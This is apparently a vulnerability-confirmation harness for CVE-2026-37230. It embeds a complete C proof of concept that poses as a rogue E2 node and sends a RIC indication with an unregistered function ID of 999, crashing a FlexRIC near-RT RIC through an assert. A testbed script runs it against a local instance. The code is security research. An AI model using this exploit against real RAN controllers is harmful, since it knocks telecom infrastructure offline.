"""Confirmation harness for CVE-2026-37230: crash on indication with unknown function ID.

A malicious RAN (E2 node) sends a RIC_INDICATION with a ran_func_id that
has no registered SM plugin. The handler calls sm_plugin_ric →
assert(it != end_it && "RAN function ID not found in the RAN") → SIGABRT.

Target crash site: plugin_ric.c:205

~$0 cost — no LLM calls.
"""

from __future__ import annotations

import argparse
import json
import re
import sys

from agent_pipeline.testbed.runner import (
    _wsl_run,
    _wsl_write_file,
    POC_BUILD_DIR,
    ASN_INCLUDE,
    NEAR_RIC_LIB,
)


MALICIOUS_INDICATION_POC = r"""
/* PoC: CVE-2026-37230 — Malicious RAN indication with unknown function ID
 *
 * Connects as a rogue E2 node (port 36421), completes valid E2 Setup
 * (with CCA), then sends a RIC_INDICATION with ran_func_id=999 that
 * has no registered SM plugin. The RIC crashes in sm_plugin_ric →
 * assert(it != end_it && "RAN function ID not found in the RAN").
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>

#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "SuccessfulOutcome.h"
#include "ProtocolIE-Field.h"
#include "GlobalE2node-ID.h"
#include "GlobalE2node-gNB-ID.h"
#include "RANfunction-Item.h"
#include "E2nodeComponentConfigAddition-Item.h"
#include "E2nodeComponentConfigAddition-List.h"
#include "E2nodeComponentInterfaceNG.h"
#include "E2nodeComponentID.h"
#include "E2nodeComponentConfiguration.h"
#include "RICindication.h"

#define TARGET_IP   "127.0.0.1"
#define TARGET_PORT 36421
#define E2AP_PPID   18

static int sctp_fd = -1;

static int sctp_connect(void)
{
    struct sockaddr_in addr;
    sctp_fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (sctp_fd < 0) { perror("socket"); return -1; }

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);

    if (connect(sctp_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect");
        close(sctp_fd);
        return -1;
    }
    return 0;
}

static int send_pdu(E2AP_PDU_t *pdu)
{
    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(
        NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, pdu, buf, sizeof(buf));
    if (er.encoded < 0) {
        fprintf(stderr, "[poc] Encode failed: %s\n",
                er.failed_type ? er.failed_type->name : "?");
        return -1;
    }
    int ret = sctp_sendmsg(sctp_fd, buf, (size_t)er.encoded,
                           NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); return -1; }
    return ret;
}

static int recv_pdu(void)
{
    uint8_t buf[8192];
    struct sctp_sndrcvinfo sinfo;
    int flags = 0;
    int ret = sctp_recvmsg(sctp_fd, buf, sizeof(buf), NULL, NULL, &sinfo, &flags);
    return ret;
}

static int send_e2_setup(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 1;
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E2setupRequest;
    E2setupRequest_t *req = &im->value.choice.E2setupRequest;

    /* TransactionID */
    E2setupRequestIEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 49;
    ie1->criticality = 0;
    ie1->value.present = E2setupRequestIEs__value_PR_TransactionID;
    ie1->value.choice.TransactionID = 8;
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie1);

    /* GlobalE2node-ID: gNB ID=88 */
    E2setupRequestIEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 3;
    ie2->criticality = 0;
    ie2->value.present = E2setupRequestIEs__value_PR_GlobalE2node_ID;
    GlobalE2node_ID_t *gid = &ie2->value.choice.GlobalE2node_ID;
    gid->present = GlobalE2node_ID_PR_gNB;
    gid->choice.gNB = calloc(1, sizeof(GlobalE2node_gNB_ID_t));
    gid->choice.gNB->global_gNB_ID.plmn_id.buf = calloc(3, 1);
    gid->choice.gNB->global_gNB_ID.plmn_id.size = 3;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[0] = 0x05;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[1] = 0xf5;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[2] = 0x01;
    gid->choice.gNB->global_gNB_ID.gnb_id.present = GNB_ID_Choice_PR_gnb_ID;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf = calloc(4, 1);
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.size = 4;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.bits_unused = 4;
    /* NB_ID = 88 → 88 << 4 = 0x580 */
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[0] = 0x00;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[1] = 0x00;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[2] = 0x05;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[3] = 0x80;
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie2);

    /* RANfunctions-List (KPM — the legitimate one) */
    E2setupRequestIEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 10;
    ie3->criticality = 0;
    ie3->value.present = E2setupRequestIEs__value_PR_RANfunctions_List;
    RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
    rf->id = 8;
    rf->criticality = 0;
    rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    rf->value.choice.RANfunction_Item.ranFunctionID = 148;
    rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;
    const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
    rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
    rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf[0] = 0;
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;
    ASN_SEQUENCE_ADD(&ie3->value.choice.RANfunctions_List.list, rf);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie3);

    /* E2nodeComponentConfigAddition (CCA) */
    E2setupRequestIEs_t *ie4 = calloc(1, sizeof(*ie4));
    ie4->id = 50;
    ie4->criticality = 0;
    ie4->value.present = E2setupRequestIEs__value_PR_E2nodeComponentConfigAddition_List;

    E2nodeComponentConfigAddition_ItemIEs_t *cca_ie = calloc(1, sizeof(*cca_ie));
    cca_ie->id = 51;
    cca_ie->criticality = 0;
    cca_ie->value.present =
        E2nodeComponentConfigAddition_ItemIEs__value_PR_E2nodeComponentConfigAddition_Item;
    E2nodeComponentConfigAddition_Item_t *cca =
        &cca_ie->value.choice.E2nodeComponentConfigAddition_Item;
    cca->e2nodeComponentInterfaceType = 0; /* NG */
    cca->e2nodeComponentID.present = E2nodeComponentID_PR_e2nodeComponentInterfaceTypeNG;
    E2nodeComponentInterfaceNG_t *ng = calloc(1, sizeof(*ng));
    const char *amf = "amf-poc";
    ng->amf_name.buf = (uint8_t *)strdup(amf);
    ng->amf_name.size = strlen(amf);
    cca->e2nodeComponentID.choice.e2nodeComponentInterfaceTypeNG = ng;
    cca->e2nodeComponentConfiguration.e2nodeComponentRequestPart.buf = calloc(1, 1);
    cca->e2nodeComponentConfiguration.e2nodeComponentRequestPart.buf[0] = 0;
    cca->e2nodeComponentConfiguration.e2nodeComponentRequestPart.size = 1;
    cca->e2nodeComponentConfiguration.e2nodeComponentResponsePart.buf = calloc(1, 1);
    cca->e2nodeComponentConfiguration.e2nodeComponentResponsePart.buf[0] = 0;
    cca->e2nodeComponentConfiguration.e2nodeComponentResponsePart.size = 1;
    ASN_SEQUENCE_ADD(&ie4->value.choice.E2nodeComponentConfigAddition_List.list, cca_ie);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie4);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}

static int send_malicious_indication(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 5; /* RICindication */
    im->criticality = 1;   /* ignore */
    im->value.present = InitiatingMessage__value_PR_RICindication;
    RICindication_t *ind = &im->value.choice.RICindication;

    /* IE 1: RICrequestID */
    RICindication_IEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 29; /* RICrequestID */
    ie1->criticality = 0; /* reject */
    ie1->value.present = RICindication_IEs__value_PR_RICrequestID;
    ie1->value.choice.RICrequestID.ricRequestorID = 1;
    ie1->value.choice.RICrequestID.ricInstanceID = 0;
    ASN_SEQUENCE_ADD(&ind->protocolIEs.list, ie1);

    /* IE 2: RANfunctionID — UNKNOWN (999, not registered) */
    RICindication_IEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 5; /* RANfunctionID */
    ie2->criticality = 0; /* reject */
    ie2->value.present = RICindication_IEs__value_PR_RANfunctionID;
    ie2->value.choice.RANfunctionID = 999;  /* non-existent */
    ASN_SEQUENCE_ADD(&ind->protocolIEs.list, ie2);

    /* IE 3: RICactionID */
    RICindication_IEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 15; /* RICactionID */
    ie3->criticality = 0;
    ie3->value.present = RICindication_IEs__value_PR_RICactionID;
    ie3->value.choice.RICactionID = 0;
    ASN_SEQUENCE_ADD(&ind->protocolIEs.list, ie3);

    /* IE 4: RICindicationSN */
    RICindication_IEs_t *ie4 = calloc(1, sizeof(*ie4));
    ie4->id = 27; /* RICindicationSN */
    ie4->criticality = 0;
    ie4->value.present = RICindication_IEs__value_PR_RICindicationSN;
    ie4->value.choice.RICindicationSN = 0;
    ASN_SEQUENCE_ADD(&ind->protocolIEs.list, ie4);

    /* IE 5: RICindicationType */
    RICindication_IEs_t *ie5 = calloc(1, sizeof(*ie5));
    ie5->id = 28; /* RICindicationType */
    ie5->criticality = 0;
    ie5->value.present = RICindication_IEs__value_PR_RICindicationType;
    ie5->value.choice.RICindicationType = 0; /* report */
    ASN_SEQUENCE_ADD(&ind->protocolIEs.list, ie5);

    /* IE 6: RICindicationHeader (minimal dummy) */
    RICindication_IEs_t *ie6 = calloc(1, sizeof(*ie6));
    ie6->id = 25; /* RICindicationHeader */
    ie6->criticality = 0;
    ie6->value.present = RICindication_IEs__value_PR_RICindicationHeader;
    ie6->value.choice.RICindicationHeader.buf = calloc(1, 1);
    ie6->value.choice.RICindicationHeader.buf[0] = 0;
    ie6->value.choice.RICindicationHeader.size = 1;
    ASN_SEQUENCE_ADD(&ind->protocolIEs.list, ie6);

    /* IE 7: RICindicationMessage (minimal dummy) */
    RICindication_IEs_t *ie7 = calloc(1, sizeof(*ie7));
    ie7->id = 26; /* RICindicationMessage */
    ie7->criticality = 0;
    ie7->value.present = RICindication_IEs__value_PR_RICindicationMessage;
    ie7->value.choice.RICindicationMessage.buf = calloc(1, 1);
    ie7->value.choice.RICindicationMessage.buf[0] = 0;
    ie7->value.choice.RICindicationMessage.size = 1;
    ASN_SEQUENCE_ADD(&ind->protocolIEs.list, ie7);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}

int main(void)
{
    printf("[poc] CVE-2026-37230: Malicious RAN indication with unknown function ID\n");

    if (sctp_connect() < 0) return 1;
    printf("[poc] Connected to RIC on port %d.\n", TARGET_PORT);

    /* Step 1: register as E2 node */
    printf("[poc] Step 1: Sending E2 Setup Request (with CCA)...\n");
    if (send_e2_setup() < 0) { close(sctp_fd); return 1; }

    usleep(2000000);
    int ret = recv_pdu();
    if (ret > 0) {
        printf("[poc] Got E2 Setup Response: %d bytes. E2 node registered.\n", ret);
    } else {
        printf("[poc] No E2 Setup Response (RIC may have crashed).\n");
        close(sctp_fd);
        return 1;
    }

    /* Step 2: send malicious indication with unknown ran_func_id=999 */
    printf("[poc] Step 2: Sending RIC Indication with ran_func_id=999 (unknown)...\n");
    if (send_malicious_indication() < 0) { close(sctp_fd); return 1; }

    usleep(2000000);
    ret = recv_pdu();
    if (ret > 0) {
        printf("[poc] Got %d bytes response (RIC still alive).\n", ret);
    } else {
        printf("[poc] No response (RIC likely crashed in sm_plugin_ric assert).\n");
    }

    close(sctp_fd);
    printf("[poc] Done.\n");
    return 0;
}
"""


TESTBED_SCRIPT = r"""#!/bin/bash
POC_BIN="${1:?usage: $0 <poc_binary>}"
FLEXRIC_DIR="/home/jacob/src/flexric"
RIC_BIN="$FLEXRIC_DIR/build/examples/ric/nearRT-RIC"
AGENT_BIN="$FLEXRIC_DIR/build/examples/emulator/agent/emu_agent_gnb"

cd "$FLEXRIC_DIR"

for p in $(pgrep -x nearRT-RIC 2>/dev/null); do kill -9 $p 2>/dev/null; done
for p in $(pgrep -x emu_agent_gnb 2>/dev/null); do kill -9 $p 2>/dev/null; done
sleep 1

$RIC_BIN > /tmp/ric_out.log 2>&1 &
RIC_PID=$!
sleep 3
if ! kill -0 $RIC_PID 2>/dev/null; then
    echo "@@RIC_FAILED@@"
    cat /tmp/ric_out.log 2>/dev/null
    exit 1
fi
echo "@@RIC_RUNNING@@"

$AGENT_BIN > /tmp/agent_out.log 2>&1 &
AGENT_PID=$!
sleep 3
echo "@@AGENT_RUNNING@@"

echo "@@POC_START@@"
timeout 30 "$POC_BIN" > /tmp/poc_out.log 2>&1
POC_RC=$?
echo "@@POC_RC=$POC_RC@@"

echo "@@POC_OUTPUT@@"
cat /tmp/poc_out.log 2>/dev/null
echo "@@POC_OUTPUT_END@@"

sleep 2
if kill -0 $RIC_PID 2>/dev/null; then
    echo "@@RIC_ALIVE@@"
    kill $RIC_PID 2>/dev/null; wait $RIC_PID 2>/dev/null
else
    wait $RIC_PID 2>/dev/null
    echo "@@RIC_CRASHED@@"
    echo "@@RIC_EXIT=$?@@"
fi
kill $AGENT_PID 2>/dev/null; wait $AGENT_PID 2>/dev/null

echo "@@RIC_LOG@@"
cat /tmp/ric_out.log 2>/dev/null | tail -50
echo "@@RIC_LOG_END@@"
echo "@@DONE@@"
"""


def run_37230_confirmation() -> dict:
    result = {
        "cve": "CVE-2026-37230",
        "type": "crash_unknown_function_id_indication",
        "target_site": "plugin_ric.c:205 — sm_plugin_ric → assert(it != end_it)",
    }

    print("[*] Compiling malicious indication PoC...")
    c_source = MALICIOUS_INDICATION_POC
    poc_name = "poc_37230_malicious_ind"
    wsl_src = f"{POC_BUILD_DIR}/{poc_name}.c"
    wsl_obj = f"{POC_BUILD_DIR}/{poc_name}.o"
    wsl_bin = f"{POC_BUILD_DIR}/{poc_name}"

    _wsl_run(f"mkdir -p {POC_BUILD_DIR}", timeout=5)
    _wsl_write_file(wsl_src, c_source)

    r1 = _wsl_run(
        f"gcc-10 -g -O0 -c -I{ASN_INCLUDE} {wsl_src} -o {wsl_obj} 2>&1",
        timeout=30,
    )
    if r1.returncode != 0:
        result["confirmed"] = False
        result["error"] = f"Compile: {r1.stdout}{r1.stderr}"
        print(f"[!] Compile failed: {result['error']}")
        return result

    r2 = _wsl_run(
        f"gcc-10 -g -O0 {wsl_obj} {NEAR_RIC_LIB} -lsctp -lpthread -ldl -lm -o {wsl_bin} 2>&1",
        timeout=30,
    )
    if r2.returncode != 0:
        result["confirmed"] = False
        result["error"] = f"Link: {r2.stdout}{r2.stderr}"
        print(f"[!] Link failed: {result['error']}")
        return result
    print(f"[+] Compiled: {wsl_bin}")

    script_path = "/tmp/flexric_37230_runner.sh"
    _wsl_write_file(script_path, TESTBED_SCRIPT)
    _wsl_run(f"chmod +x {script_path}", timeout=5)

    print("[*] Running malicious indication PoC against testbed...")
    r = _wsl_run(f"bash {script_path} {wsl_bin}", timeout=90)
    output = r.stdout + r.stderr

    result["ric_started"] = "@@RIC_RUNNING@@" in output
    result["ric_crashed"] = "@@RIC_CRASHED@@" in output
    result["ric_alive"] = "@@RIC_ALIVE@@" in output

    m = re.search(r"@@RIC_EXIT=(\d+)@@", output)
    if m:
        result["ric_exit_code"] = int(m.group(1))

    m = re.search(r"@@POC_OUTPUT@@\n?(.*?)@@POC_OUTPUT_END@@", output, re.DOTALL)
    poc_out = m.group(1).strip() if m else ""
    result["poc_output"] = poc_out

    m = re.search(r"@@RIC_LOG@@\n?(.*?)@@RIC_LOG_END@@", output, re.DOTALL)
    ric_log = m.group(1).strip() if m else ""
    result["ric_log_tail"] = ric_log

    crash_site = ""
    for pattern in [
        r"([\w_]+\.c):(\d+).*[Aa]ssert",
        r"[Aa]ssertion.*failed.*([\w_]+\.c):(\d+)",
        r"([\w_]+\.c):(\d+):.*[Aa]ssertion",
    ]:
        m2 = re.search(pattern, ric_log, re.IGNORECASE)
        if m2:
            crash_site = f"{m2.group(1)}:{m2.group(2)}"
            break

    if result["ric_crashed"]:
        result["confirmed"] = True
        result["crash_site"] = crash_site or "unknown (SIGABRT, see log)"
        result["evidence"] = (
            f"RIC crashed (exit {result.get('ric_exit_code','?')}) "
            f"at {crash_site or 'assert in sm_plugin_ric'} when malicious "
            f"RAN sent RIC_INDICATION with unknown ran_func_id=999."
        )
    else:
        result["confirmed"] = False
        result["note"] = "RIC did not crash — indication may not have reached the handler."

    return result


def main():
    parser = argparse.ArgumentParser(description="CVE-2026-37230 confirmation")
    parser.add_argument("--output", "-o", type=str, default=None)
    args = parser.parse_args()

    result = run_37230_confirmation()

    output_json = json.dumps(result, indent=2)
    if args.output:
        with open(args.output, "w") as f:
            f.write(output_json)
        print(f"[*] Results written to {args.output}")
    else:
        print(output_json)

    if result.get("confirmed"):
        print(f"\n[+] CVE-2026-37230 CONFIRMED: crash at {result.get('crash_site','?')}")
    else:
        print(f"\n[-] NOT CONFIRMED: {result.get('note', result.get('error', 'unknown'))}")

    return 0 if result.get("confirmed") else 1


if __name__ == "__main__":
    sys.exit(main())
